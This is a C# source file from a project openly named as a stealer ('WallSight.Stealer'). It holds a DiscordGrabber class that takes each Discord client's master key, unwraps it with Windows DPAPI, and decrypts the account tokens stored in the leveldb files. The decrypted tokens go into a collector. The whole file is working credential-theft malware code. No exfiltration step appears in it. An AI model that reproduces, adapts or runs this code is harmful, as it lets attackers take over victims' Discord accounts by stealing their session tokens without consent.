using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using static WallSight.Stealer.Utils.Base64Util;
using static WallSight.Stealer.Utils.FindPatternUtil;

namespace WallSight.Stealer.Core;

public static class DiscordGrabber
{
    public static void Extract()
    {
        string appData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        string[] clients = { "discord", "discordcanary", "discordptb" };

        foreach (var client in clients)
        {
            string localStatePath = Path.Combine(appData, client, "Local State");
            if (!File.Exists(localStatePath))
                continue;

            string json = File.ReadAllText(localStatePath);
            using JsonDocument doc = JsonDocument.Parse(json);
            string? encryptedKeyB64 = doc
                .RootElement.GetProperty("os_crypt")
                .GetProperty("encrypted_key")
                .GetString();

            if (encryptedKeyB64 == null)
            {
                Collector.DiscordErrors.Add(
                    $"[CLIENT: {client}] Encrypted Master key in base64 is null"
                );
                continue;
            }

            byte[] encryptedKey = Convert.FromBase64String(encryptedKeyB64);
            byte[] keyData = new byte[encryptedKey.Length - 5];
            Array.Copy(encryptedKey, 5, keyData, 0, keyData.Length);
            byte[] masterKey = ProtectedData.Unprotect(
                keyData,
                null,
                DataProtectionScope.CurrentUser
            );

            if (masterKey.Length != 32)
            {
                Collector.DiscordErrors.Add(
                    $"[CLIENT: {client}] Decrypted Master key length doesn't equal to 32"
                );
                continue;
            }

            string levelDbPath = Path.Combine(appData, client, "Local Storage", "leveldb");
            if (!Directory.Exists(levelDbPath))
            {
                Collector.DiscordErrors.Add($"[CLIENT: {client}] Directory leveldb doesn't exist");
                continue;
            }

            foreach (
                string file in Directory
                    .GetFiles(levelDbPath, "*.ldb")
                    .Concat(Directory.GetFiles(levelDbPath, "*.log"))
                    .ToArray()
            )
            {
                byte[] content = [];

                try
                {
                    content = File.ReadAllBytes(file);
                }
                catch (IOException ex)
                {
                    Collector.DiscordErrors.Add(
                        $"[CLIENT: {client}] IOException trace: {ex.Message}"
                    );
                    continue;
                }

                string prefix = "dQw4w9WgXcQ:";
                byte[] prefixBytes = Encoding.UTF8.GetBytes(prefix);
                int index = IndexOf(content, prefixBytes);
                if (index == -1)
                {
                    continue;
                }

                int start = index + prefixBytes.Length;
                int end = start;
                while (end < content.Length && IsBase64Char(content[end]))
                    end++;
                if (end - start < 10)
                {
                    Collector.DiscordErrors.Add(
                        $"[CLIENT: {client}] Token parsed incorrect, token length smaller then 10"
                    );
                    continue;
                }

                string encryptedPart = Encoding.UTF8.GetString(content, start, end - start);

                byte[] encryptedBytes;
                try
                {
                    encryptedBytes = Convert.FromBase64String(encryptedPart);
                }
                catch (FormatException)
                {
                    Collector.DiscordErrors.Add(
                        $"[CLIENT: {client}] Token conversion error from BASE64"
                    );
                    continue;
                }

                if (encryptedBytes.Length < 3 + 12 + 16)
                {
                    Collector.DiscordErrors.Add(
                        $"[CLIENT: {client}] Ecrypted token has incorrect length"
                    );
                    continue;
                }

                string version = Encoding.ASCII.GetString(encryptedBytes, 0, 3);
                if (version != "v10" && version != "v11")
                {
                    Collector.DiscordErrors.Add($"[CLIENT: {client}] DPAPI version is incorrect");
                    continue;
                }

                int offset = 3;
                byte[] iv = new byte[12];
                byte[] ciphertextWithTag = new byte[encryptedBytes.Length - offset - 12];
                Array.Copy(encryptedBytes, offset, iv, 0, 12);
                Array.Copy(
                    encryptedBytes,
                    offset + 12,
                    ciphertextWithTag,
                    0,
                    ciphertextWithTag.Length
                );

                byte[] decrypted = new byte[ciphertextWithTag.Length - 16];
                try
                {
                    using var aes = new AesGcm(masterKey, 16);
                    aes.Decrypt(
                        iv,
                        ciphertextWithTag.AsSpan(0, ciphertextWithTag.Length - 16),
                        ciphertextWithTag.AsSpan(ciphertextWithTag.Length - 16),
                        decrypted
                    );
                }
                catch (AuthenticationTagMismatchException)
                {
                    Collector.DiscordErrors.Add(
                        $"[CLIENT: {client}] Token decryption error, tag mismatch"
                    );
                    continue;
                }

                Collector.DiscordTokens.Add(Encoding.UTF8.GetString(decrypted));
            }
        }
    }
}
